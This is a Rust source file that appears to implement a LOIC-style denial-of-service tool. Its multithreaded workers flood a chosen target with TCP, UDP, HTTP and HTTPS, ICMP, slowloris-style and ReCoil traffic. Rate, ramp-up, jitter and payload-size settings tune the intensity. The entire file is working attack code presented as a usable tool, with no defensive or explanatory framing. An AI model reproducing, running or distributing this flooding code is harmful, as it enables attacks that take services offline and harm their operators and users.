use std::io::{Read, Write};
use std::net::{SocketAddr, TcpStream, ToSocketAddrs, UdpSocket};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::Arc;
use std::thread::{self, JoinHandle};
use std::time::{Duration, Instant};

use crate::functions::{random_http_header, random_string};

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Protocol {
    None = 0,
    Tcp = 1,
    Udp = 2,
    Http = 3,
    SlowLoic = 4,
    ReCoil = 5,
    Icmp = 6,
}

impl Protocol {
    pub fn parse(s: &str) -> Protocol {
        match s.trim().to_ascii_lowercase().as_str() {
            "tcp" => Protocol::Tcp,
            "udp" => Protocol::Udp,
            "http" => Protocol::Http,
            "slowloic" | "slowloris" => Protocol::SlowLoic,
            "recoil" => Protocol::ReCoil,
            "icmp" => Protocol::Icmp,
            _ => Protocol::None,
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            Protocol::None => "None",
            Protocol::Tcp => "TCP",
            Protocol::Udp => "UDP",
            Protocol::Http => "HTTP",
            Protocol::SlowLoic => "slowLOIC",
            Protocol::ReCoil => "ReCoil",
            Protocol::Icmp => "ICMP",
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ReqState {
    Ready = 0,
    Connecting = 1,
    Requesting = 2,
    Downloading = 3,
    Completed = 4,
    Failed = 5,
}

#[derive(Clone, Debug)]
pub struct Config {
    pub target_ip: String,
    pub target_host: String,
    pub port: u16,
    pub protocol: Protocol,
    pub threads: usize,
    pub delay: i32,
    pub timeout: u32,
    pub subsite: String,
    pub data: String,
    pub wait_reply: bool,
    pub random_sub: bool,
    pub random_msg: bool,
    pub use_get: bool,
    pub gzip: bool,
    pub socks_per_thread: usize,
    // Unified fork features (from shahzaneer/LOIC Python Edition).
    pub tls: bool,
    pub ipv6: bool,
    pub rate_limit: u32,
    pub ramp_up_ms: u64,
    pub jitter_ms: u64,
    pub payload_size: usize,
    pub extra_headers: Vec<String>,
    pub duration_ms: u64,
    pub verify_response: bool,
}

impl Default for Config {
    fn default() -> Self {
        Config {
            target_ip: String::new(),
            target_host: String::new(),
            port: 80,
            protocol: Protocol::Tcp,
            threads: 10,
            delay: 0,
            timeout: 30,
            subsite: "/".into(),
            data: "U dun goofed".into(),
            wait_reply: false,
            random_sub: false,
            random_msg: false,
            use_get: false,
            gzip: false,
            socks_per_thread: 25,
            tls: false,
            ipv6: false,
            rate_limit: 0,
            ramp_up_ms: 0,
            jitter_ms: 0,
            payload_size: 0,
            extra_headers: Vec::new(),
            duration_ms: 0,
            verify_response: true,
        }
    }
}

pub struct WorkerStats {
    requested: AtomicU64,
    downloaded: AtomicU64,
    failed: AtomicU64,
    bytes_sent: AtomicU64,
    bytes_received: AtomicU64,
    state: AtomicUsize,
}

impl WorkerStats {
    fn new() -> Self {
        WorkerStats {
            requested: AtomicU64::new(0),
            downloaded: AtomicU64::new(0),
            failed: AtomicU64::new(0),
            bytes_sent: AtomicU64::new(0),
            bytes_received: AtomicU64::new(0),
            state: AtomicUsize::new(ReqState::Ready as usize),
        }
    }
    fn set_state(&self, s: ReqState) {
        self.state.store(s as usize, Ordering::Relaxed);
    }
    fn inc_requested(&self, n: u64) {
        self.requested.fetch_add(n, Ordering::Relaxed);
    }
    fn inc_downloaded(&self) {
        self.downloaded.fetch_add(1, Ordering::Relaxed);
    }
    fn inc_failed(&self) {
        self.failed.fetch_add(1, Ordering::Relaxed);
    }
    fn add_sent(&self, n: u64) {
        self.bytes_sent.fetch_add(n, Ordering::Relaxed);
    }
    fn add_received(&self, n: u64) {
        self.bytes_received.fetch_add(n, Ordering::Relaxed);
    }
}

#[derive(Clone, Debug, Default)]
pub struct Snapshot {
    pub idle: usize,
    pub connecting: usize,
    pub requesting: usize,
    pub downloading: usize,
    pub requested: u64,
    pub downloaded: u64,
    pub failed: u64,
    pub bytes_sent: u64,
    pub bytes_received: u64,
}

impl Snapshot {
    pub fn total(&self) -> u64 {
        self.requested + self.failed
    }
}

pub struct AttackController {
    stop: Arc<AtomicBool>,
    workers: Vec<Arc<WorkerStats>>,
    handles: Vec<JoinHandle<()>>,
}

impl AttackController {
    pub fn start(cfg: Config) -> AttackController {
        let stop = Arc::new(AtomicBool::new(false));
        let threads = cfg.threads.max(1);
        let mut workers = Vec::with_capacity(threads);
        let mut handles = Vec::with_capacity(threads);
        let addrs = resolve_targets(&cfg);
        for index in 0..threads {
            let ws = Arc::new(WorkerStats::new());
            workers.push(ws.clone());
            let stop = stop.clone();
            let cfg = cfg.clone();
            let addrs = addrs.clone();
            let h = thread::Builder::new()
                .name(format!("loic-worker-{}", index))
                .spawn(move || {
                    if cfg.ramp_up_ms > 0 && threads > 1 {
                        let stagger = cfg.ramp_up_ms / threads as u64;
                        sleep_interruptible(&stop, stagger * index as u64);
                    }
                    run_worker(&cfg, &ws, &stop, addrs);
                })
                .ok();
            if let Some(h) = h {
                handles.push(h);
            }
        }
        AttackController { stop, workers, handles }
    }

    pub fn stop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        for h in self.handles.drain(..) {
            let _ = h.join();
        }
    }

    pub fn is_running(&self) -> bool {
        !self.stop.load(Ordering::Relaxed)
    }

    pub fn snapshot(&self) -> Snapshot {
        let mut s = Snapshot::default();
        for w in &self.workers {
            s.requested += w.requested.load(Ordering::Relaxed);
            s.downloaded += w.downloaded.load(Ordering::Relaxed);
            s.failed += w.failed.load(Ordering::Relaxed);
            s.bytes_sent += w.bytes_sent.load(Ordering::Relaxed);
            s.bytes_received += w.bytes_received.load(Ordering::Relaxed);
            match w.state.load(Ordering::Relaxed) {
                x if x == ReqState::Connecting as usize => s.connecting += 1,
                x if x == ReqState::Requesting as usize => s.requesting += 1,
                x if x == ReqState::Downloading as usize => s.downloading += 1,
                x if x == ReqState::Failed as usize => {}
                _ => s.idle += 1,
            }
        }
        s
    }
}

impl Drop for AttackController {
    fn drop(&mut self) {
        self.stop();
    }
}

fn resolve_targets(cfg: &Config) -> Vec<SocketAddr> {
    let host = if cfg.target_ip.is_empty() {
        if cfg.target_host.is_empty() {
            return Vec::new();
        }
        cfg.target_host.clone()
    } else {
        cfg.target_ip.clone()
    };
    let host = host.trim_matches(['[', ']']);
    let port = cfg.port;
    if let Ok(ip) = host.parse::<std::net::IpAddr>() {
        return vec![SocketAddr::new(ip, port)];
    }
    match (host, port).to_socket_addrs() {
        Ok(iter) => {
            let all: Vec<SocketAddr> = iter.collect();
            let filtered: Vec<SocketAddr> = all
                .iter()
                .copied()
                .filter(|a| if cfg.ipv6 { a.is_ipv6() } else { a.is_ipv4() })
                .collect();
            if filtered.is_empty() {
                all
            } else {
                filtered
            }
        }
        Err(_) => Vec::new(),
    }
}

fn sleep_interruptible(stop: &AtomicBool, ms: u64) {
    let mut remaining = ms;
    while remaining > 0 && !stop.load(Ordering::Relaxed) {
        let step = remaining.min(20);
        thread::sleep(Duration::from_millis(step));
        remaining -= step;
    }
}

fn pace(stop: &AtomicBool, cfg: &Config, last: &mut Instant, count: &mut u32) {
    if cfg.rate_limit > 0 {
        *count += 1;
        if *count >= cfg.rate_limit {
            let elapsed = last.elapsed().as_millis() as u64;
            if elapsed < 1000 {
                sleep_interruptible(stop, 1000 - elapsed);
            }
            *last = Instant::now();
            *count = 0;
        }
    }
    let mut ms = if cfg.delay >= 0 { (cfg.delay + 1) as u64 } else { 0 };
    if cfg.jitter_ms > 0 {
        ms += ((crate::functions::random_u64()) % (cfg.jitter_ms + 1)).max(0);
    }
    if ms > 0 {
        sleep_interruptible(stop, ms);
    }
}

fn run_worker(cfg: &Config, ws: &WorkerStats, stop: &Arc<AtomicBool>, addrs: Vec<SocketAddr>) {
    let deadline = if cfg.duration_ms > 0 {
        Some(Instant::now() + Duration::from_millis(cfg.duration_ms))
    } else {
        None
    };
    while !stop.load(Ordering::Relaxed) {
        if let Some(d) = deadline {
            if Instant::now() >= d {
                break;
            }
        }
        match cfg.protocol {
            Protocol::Tcp => tcp_worker(cfg, ws, stop, &addrs),
            Protocol::Udp => udp_worker(cfg, ws, stop, &addrs),
            Protocol::Http => {
                if cfg.tls {
                    winhttp_worker(cfg, ws, stop, &addrs);
                } else {
                    http_worker(cfg, ws, stop, &addrs);
                }
            }
            Protocol::SlowLoic => slow_worker(cfg, ws, stop, &addrs),
            Protocol::ReCoil => recoil_worker(cfg, ws, stop, &addrs),
            Protocol::Icmp => icmp_worker(cfg, ws, stop, &addrs),
            Protocol::None => {
                ws.set_state(ReqState::Failed);
                sleep_interruptible(stop, 100);
            }
        }
        ws.set_state(ReqState::Ready);
        if !stop.load(Ordering::Relaxed) {
            sleep_interruptible(stop, 5);
        }
    }
    ws.set_state(ReqState::Ready);
}

fn connect_any(
    addrs: &[SocketAddr],
    timeout: Duration,
) -> Result<TcpStream, std::io::Error> {
    let mut last_err = std::io::Error::new(std::io::ErrorKind::AddrNotAvailable, "no address");
    for a in addrs {
        match TcpStream::connect_timeout(a, timeout) {
            Ok(s) => return Ok(s),
            Err(e) => last_err = e,
        }
    }
    Err(last_err)
}

fn tcp_payload(cfg: &Config) -> Vec<u8> {
    let mut s = cfg.data.clone();
    if cfg.random_msg {
        s.push_str(&random_string(6));
    }
    if cfg.payload_size > 0 && s.len() < cfg.payload_size {
        let pad = cfg.payload_size - s.len();
        s.push_str(&"X".repeat(pad));
    }
    s.into_bytes()
}

fn tcp_worker(cfg: &Config, ws: &WorkerStats, stop: &Arc<AtomicBool>, addrs: &[SocketAddr]) {
    let timeout = Duration::from_secs(cfg.timeout.clamp(1, 60) as u64);
    let mut last = Instant::now();
    let mut count = 0u32;
    while !stop.load(Ordering::Relaxed) {
        ws.set_state(ReqState::Connecting);
        let mut stream = match connect_any(addrs, timeout) {
            Ok(s) => s,
            Err(_) => {
                ws.inc_failed();
                return;
            }
        };
        let _ = stream.set_nodelay(true);
        let _ = stream.set_write_timeout(Some(timeout));
        if cfg.wait_reply {
            let _ = stream.set_read_timeout(Some(timeout));
        }
        ws.set_state(ReqState::Requesting);
        let mut buf = [0u8; 128];
        loop {
            if stop.load(Ordering::Relaxed) {
                return;
            }
            let payload = tcp_payload(cfg);
            match stream.write_all(&payload) {
                Ok(()) => {
                    ws.inc_requested(1);
                    ws.add_sent(payload.len() as u64);
                    if cfg.wait_reply {
                        match stream.read(&mut buf) {
                            Ok(n) if n > 0 => ws.add_received(n as u64),
                            Ok(_) => {}
                            Err(_) => {}
                        }
                    }
                    pace(stop, cfg, &mut last, &mut count);
                }
                Err(_) => {
                    ws.inc_failed();
                    break;
                }
            }
        }
    }
}

fn udp_worker(cfg: &Config, ws: &WorkerStats, stop: &Arc<AtomicBool>, addrs: &[SocketAddr]) {
    let target = match addrs.first() {
        Some(a) => *a,
        None => {
            ws.inc_failed();
            return;
        }
    };
    let bind = if target.is_ipv6() { "[::]:0" } else { "0.0.0.0:0" };
    let socket = match UdpSocket::bind(bind) {
        Ok(s) => s,
        Err(_) => {
            ws.inc_failed();
            return;
        }
    };
    let timeout = Duration::from_secs(cfg.timeout.clamp(1, 60) as u64);
    let _ = socket.set_read_timeout(Some(timeout));
    ws.set_state(ReqState::Requesting);
    let mut last = Instant::now();
    let mut count = 0u32;
    let mut buf = [0u8; 128];
    while !stop.load(Ordering::Relaxed) {
        let payload = tcp_payload(cfg);
        match socket.send_to(&payload, target) {
            Ok(n) => {
                ws.inc_requested(1);
                ws.add_sent(n as u64);
                if cfg.wait_reply {
                    if let Ok((n, _)) = socket.recv_from(&mut buf) {
                        ws.add_received(n as u64);
                    }
                }
                pace(stop, cfg, &mut last, &mut count);
            }
            Err(_) => {
                ws.inc_failed();
                thread::sleep(Duration::from_millis(10));
            }
        }
    }
}

fn host_header(cfg: &Config) -> String {
    if !cfg.target_host.is_empty() {
        cfg.target_host.clone()
    } else {
        cfg.target_ip.clone()
    }
}

fn http_worker(cfg: &Config, ws: &WorkerStats, stop: &Arc<AtomicBool>, addrs: &[SocketAddr]) {
    let timeout = Duration::from_secs(cfg.timeout.clamp(1, 60) as u64);
    let host = host_header(cfg);
    let mut last = Instant::now();
    let mut count = 0u32;
    while !stop.load(Ordering::Relaxed) {
        ws.set_state(ReqState::Connecting);
        let mut stream = match connect_any(addrs, timeout) {
            Ok(s) => s,
            Err(_) => {
                ws.inc_failed();
                ws.set_state(ReqState::Failed);
                sleep_interruptible(stop, 10);
                continue;
            }
        };
        let _ = stream.set_nodelay(true);
        let _ = stream.set_write_timeout(Some(timeout));
        let req = random_http_header(
            if cfg.use_get { "GET" } else { "HEAD" },
            &cfg.subsite,
            &host,
            cfg.random_sub,
            cfg.gzip,
            0,
            &cfg.extra_headers,
        );
        ws.set_state(ReqState::Requesting);
        let started = Instant::now();
        match stream.write_all(&req) {
            Ok(()) => {
                ws.inc_requested(1);
                ws.add_sent(req.len() as u64);
                ws.set_state(ReqState::Downloading);
                if cfg.wait_reply {
                    let _ = stream.set_read_timeout(Some(timeout));
                    let mut buf = [0u8; 512];
                    match stream.read(&mut buf) {
                        Ok(n) if n > 0 => {
                            ws.add_received(n as u64);
                            ws.inc_downloaded();
                        }
                        Ok(_) => {
                            ws.inc_downloaded();
                        }
                        Err(_) => {
                            ws.inc_failed();
                        }
                    }
                } else if started.elapsed() > timeout {
                    ws.inc_failed();
                } else {
                    ws.inc_downloaded();
                }
            }
            Err(_) => {
                ws.inc_failed();
            }
        }
        drop(stream);
        pace(stop, cfg, &mut last, &mut count);
    }
}

fn slow_worker(cfg: &Config, ws: &WorkerStats, stop: &Arc<AtomicBool>, addrs: &[SocketAddr]) {
    let timeout = Duration::from_secs(cfg.timeout.clamp(1, 60) as u64);
    let host = host_header(cfg);
    let max_sockets = cfg.socks_per_thread.max(1);
    let mut last = Instant::now();
    let mut count = 0u32;
    while !stop.load(Ordering::Relaxed) {
        ws.set_state(ReqState::Connecting);
        let deadline = Instant::now() + timeout;
        let mut sockets: Vec<TcpStream> = Vec::with_capacity(max_sockets);
        while !stop.load(Ordering::Relaxed) && Instant::now() < deadline {
            if sockets.len() >= max_sockets {
                sleep_interruptible(stop, 20);
                continue;
            }
            let mut stream = match connect_any(addrs, timeout) {
                Ok(s) => s,
                Err(_) => {
                    ws.inc_failed();
                    sleep_interruptible(stop, 10);
                    continue;
                }
            };
            let _ = stream.set_nodelay(true);
            let _ = stream.set_write_timeout(Some(timeout));
            let method = if cfg.use_get { "GET" } else { "POST" };
            let sub = format!(
                "{}{}",
                cfg.subsite,
                if cfg.random_sub { random_string(6) } else { String::new() }
            );
            let mut head = format!(
                "{} {} HTTP/1.1\r\nHost: {}\r\nUser-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.0)\r\nKeep-Alive: 300\r\nConnection: keep-alive\r\nContent-Length: 42\r\n",
                method, sub, host
            );
            if cfg.gzip {
                head.push_str("Accept-Encoding: gzip,deflate\r\n");
            }
            for h in &cfg.extra_headers {
                head.push_str(h.trim_end_matches(['\r', '\n']));
                head.push_str("\r\n");
            }
            head.push_str("\r\n");
            ws.set_state(ReqState::Requesting);
            if stream.write_all(head.as_bytes()).is_ok() {
                ws.inc_requested(1);
                ws.add_sent(head.len() as u64);
                sockets.push(stream);
            } else {
                ws.inc_failed();
            }
            pace(stop, cfg, &mut last, &mut count);
        }
        ws.set_state(ReqState::Downloading);
        sleep_interruptible(stop, 50);
        ws.inc_downloaded();
        drop(sockets);
    }
}

fn recoil_worker(cfg: &Config, ws: &WorkerStats, stop: &Arc<AtomicBool>, addrs: &[SocketAddr]) {
    let timeout_ms = if cfg.timeout == 0 { 30000 } else { (cfg.timeout as u64) * 1000 };
    let timeout = Duration::from_millis(timeout_ms);
    let host = host_header(cfg);
    let max_sockets = cfg.socks_per_thread.max(1);
    let mut last = Instant::now();
    let mut count = 0u32;
    let mut redirect = String::new();
    while !stop.load(Ordering::Relaxed) {
        ws.set_state(ReqState::Connecting);
        let deadline = Instant::now() + timeout;
        let mut sockets: Vec<TcpStream> = Vec::with_capacity(max_sockets);
        while !stop.load(Ordering::Relaxed) && Instant::now() < deadline {
            if sockets.len() >= max_sockets {
                sleep_interruptible(stop, 20);
                continue;
            }
            let mut stream = match connect_any(addrs, timeout) {
                Ok(s) => s,
                Err(_) => {
                    ws.inc_failed();
                    sleep_interruptible(stop, 10);
                    continue;
                }
            };
            let _ = stream.set_nodelay(true);
            let _ = stream.set_write_timeout(Some(timeout));
            let _ = stream.set_read_timeout(Some(Duration::from_millis(200)));
            let path = if redirect.is_empty() {
                cfg.subsite.clone()
            } else {
                redirect.clone()
            };
            let req = random_http_header(
                "GET",
                &path,
                &host,
                cfg.random_sub && redirect.is_empty(),
                cfg.gzip,
                300,
                &cfg.extra_headers,
            );
            ws.set_state(ReqState::Requesting);
            if stream.write_all(&req).is_ok() {
                ws.inc_requested(1);
                ws.add_sent(req.len() as u64);
                sockets.push(stream);
            } else {
                ws.inc_failed();
            }
            pace(stop, cfg, &mut last, &mut count);
            let _ = &mut redirect;
        }
        ws.set_state(ReqState::Downloading);
        let mut buf = [0u8; 64];
        for stream in sockets.iter_mut() {
            if stop.load(Ordering::Relaxed) {
                break;
            }
            match stream.read(&mut buf) {
                Ok(n) if n > 0 => {
                    ws.add_received(n as u64);
                    ws.inc_downloaded();
                }
                _ => {}
            }
        }
        sleep_interruptible(stop, 50);
        drop(sockets);
    }
}

// ---- WinHTTP (TLS / HTTPS) -------------------------------------------------

#[link(name = "winhttp")]
unsafe extern "system" {
    fn WinHttpOpen(
        pszAgentW: *const u16,
        dwAccessType: u32,
        pszProxyW: *const u16,
        pszProxyBypassW: *const u16,
        dwFlags: u32,
    ) -> isize;
    fn WinHttpConnect(
        hSession: isize,
        pswzServerName: *const u16,
        nServerPort: u16,
        dwReserved: u32,
    ) -> isize;
    fn WinHttpOpenRequest(
        hConnect: isize,
        pwszVerb: *const u16,
        pwszObjectName: *const u16,
        pwszVersion: *const u16,
        pwszReferrer: *const u16,
        ppwszAcceptTypes: *const *const u16,
        dwFlags: u32,
    ) -> isize;
    fn WinHttpSendRequest(
        hRequest: isize,
        lpszHeaders: *const u16,
        dwHeadersLength: u32,
        lpOptional: *const std::ffi::c_void,
        dwOptionalLength: u32,
        dwTotalLength: u32,
        dwContext: usize,
    ) -> i32;
    fn WinHttpReceiveResponse(hRequest: isize, lpReserved: *mut std::ffi::c_void) -> i32;
    fn WinHttpReadData(
        hRequest: isize,
        lpBuffer: *mut std::ffi::c_void,
        dwNumberOfBytesToRead: u32,
        lpdwNumberOfBytesRead: *mut u32,
    ) -> i32;
    fn WinHttpSetTimeouts(
        hInternet: isize,
        nResolveTimeout: i32,
        nConnectTimeout: i32,
        nSendTimeout: i32,
        nReceiveTimeout: i32,
    ) -> i32;
    fn WinHttpCloseHandle(hInternet: isize) -> i32;
}

const WINHTTP_ACCESS_TYPE_NO_PROXY: u32 = 1;
const WINHTTP_FLAG_SECURE: u32 = 0x00800000;

fn winhttp_worker(cfg: &Config, ws: &WorkerStats, stop: &Arc<AtomicBool>, addrs: &[SocketAddr]) {
    let host = host_header(cfg);
    let _ = addrs;
    let timeout_ms = (cfg.timeout.clamp(1, 60) as i32) * 1000;
    let agent = crate::win32::wide("LOIC-RS/2.9.99");
    let hostw = crate::win32::wide(&host);
    let session = unsafe {
        WinHttpOpen(
            agent.as_ptr(),
            WINHTTP_ACCESS_TYPE_NO_PROXY,
            std::ptr::null(),
            std::ptr::null(),
            0,
        )
    };
    if session == 0 {
        ws.inc_failed();
        return;
    }
    unsafe {
        WinHttpSetTimeouts(session, timeout_ms, timeout_ms, timeout_ms, timeout_ms);
    }
    let conn = unsafe { WinHttpConnect(session, hostw.as_ptr(), cfg.port, 0) };
    if conn == 0 {
        ws.inc_failed();
        unsafe { WinHttpCloseHandle(session) };
        return;
    }
    let verb = crate::win32::wide(if cfg.use_get { "GET" } else { "HEAD" });
    let mut last = Instant::now();
    let mut count = 0u32;
    let mut recv_buf = [0u8; 1024];
    while !stop.load(Ordering::Relaxed) {
        ws.set_state(ReqState::Requesting);
        let mut path = format!(
            "{}{}",
            cfg.subsite,
            if cfg.random_sub { random_string(6) } else { String::new() }
        );
        if !path.starts_with('/') {
            path.insert(0, '/');
        }
        let pathw = crate::win32::wide(&path);
        let flags = if cfg.tls { WINHTTP_FLAG_SECURE } else { 0 };
        let req = unsafe {
            WinHttpOpenRequest(
                conn,
                verb.as_ptr(),
                pathw.as_ptr(),
                std::ptr::null(),
                std::ptr::null(),
                std::ptr::null(),
                flags,
            )
        };
        if req == 0 {
            ws.inc_failed();
            sleep_interruptible(stop, 10);
            continue;
        }
        let mut extra = String::new();
        if cfg.gzip {
            extra.push_str("Accept-Encoding: gzip, deflate\r\n");
        }
        if !cfg.target_host.is_empty() && cfg.target_ip != cfg.target_host {
            extra.push_str(&format!("Host: {}\r\n", cfg.target_host));
        }
        for h in &cfg.extra_headers {
            extra.push_str(h.trim_end_matches(['\r', '\n']));
            extra.push_str("\r\n");
        }
        let headers_w = if extra.is_empty() {
            None
        } else {
            Some(crate::win32::wide(&extra))
        };
        let (hptr, hlen) = match headers_w.as_ref() {
            Some(v) => (v.as_ptr(), (v.len() - 1) as u32),
            None => (std::ptr::null(), 0),
        };
        let ok = unsafe { WinHttpSendRequest(req, hptr, hlen, std::ptr::null(), 0, 0, 0) } != 0;
        if ok && unsafe { WinHttpReceiveResponse(req, std::ptr::null_mut()) } != 0 {
            ws.inc_requested(1);
            ws.set_state(ReqState::Downloading);
            if cfg.wait_reply {
                let mut n: u32 = 0;
                let r = unsafe {
                    WinHttpReadData(
                        req,
                        recv_buf.as_mut_ptr() as *mut std::ffi::c_void,
                        recv_buf.len() as u32,
                        &mut n,
                    )
                };
                if r != 0 && n > 0 {
                    ws.add_received(n as u64);
                }
            }
            ws.inc_downloaded();
        } else {
            ws.inc_failed();
            ws.set_state(ReqState::Failed);
        }
        unsafe { WinHttpCloseHandle(req) };
        pace(stop, cfg, &mut last, &mut count);
    }
    unsafe {
        WinHttpCloseHandle(conn);
        WinHttpCloseHandle(session);
    }
}

// ---- ICMP via iphlpapi -----------------------------------------------------

#[link(name = "iphlpapi")]
unsafe extern "system" {
    fn IcmpCreateFile() -> isize;
    fn IcmpCloseHandle(icmpHandle: isize) -> i32;
    fn IcmpSendEcho(
        icmpHandle: isize,
        destinationAddress: u32,
        requestData: *const u8,
        requestSize: u16,
        requestOptions: *const std::ffi::c_void,
        replyBuffer: *mut u8,
        replySize: u32,
        timeout: u32,
    ) -> u32;
}

#[repr(C)]
struct IpOptionInformation {
    ttl: u8,
    tos: u8,
    flags: u8,
    options_size: u8,
    options_data: u32,
}

fn icmp_worker(cfg: &Config, ws: &WorkerStats, stop: &Arc<AtomicBool>, addrs: &[SocketAddr]) {
    let ipv4 = addrs
        .iter()
        .find_map(|a| match a.ip() {
            std::net::IpAddr::V4(v4) => Some(u32::from(v4)),
            _ => None,
        });
    let dest = match ipv4 {
        Some(ip) => ip,
        None => {
            ws.inc_failed();
            ws.set_state(ReqState::Failed);
            return;
        }
    };
    let handle = unsafe { IcmpCreateFile() };
    if handle == -1 || handle == 0 {
        ws.inc_failed();
        ws.set_state(ReqState::Failed);
        return;
    }
    let timeout_ms = (cfg.timeout.clamp(1, 60) as u32) * 1000;
    let mut reply = vec![0u8; 1024];
    let mut last = Instant::now();
    let mut count = 0u32;
    ws.set_state(ReqState::Requesting);
    let mut payload_base = cfg.data.as_bytes().to_vec();
    if payload_base.len() > 1000 {
        payload_base.truncate(1000);
    }
    while !stop.load(Ordering::Relaxed) {
        let mut payload = payload_base.clone();
        if cfg.random_msg {
            payload.extend_from_slice(random_string(6).as_bytes());
        }
        if payload.is_empty() {
            payload.extend_from_slice(b"LOIC");
        }
        let req_size = payload.len().min(65535) as u16;
        let replies = unsafe {
            IcmpSendEcho(
                handle,
                dest,
                payload.as_ptr(),
                req_size,
                std::ptr::null(),
                reply.as_mut_ptr(),
                reply.len() as u32,
                timeout_ms,
            )
        };
        ws.inc_requested(1);
        ws.add_sent(req_size as u64);
        if replies > 0 {
            ws.inc_downloaded();
            ws.add_received(reply.len() as u64);
            ws.set_state(ReqState::Requesting);
        } else {
            ws.inc_failed();
            ws.set_state(ReqState::Failed);
        }
        pace(stop, cfg, &mut last, &mut count);
    }
    unsafe { IcmpCloseHandle(handle) };
}
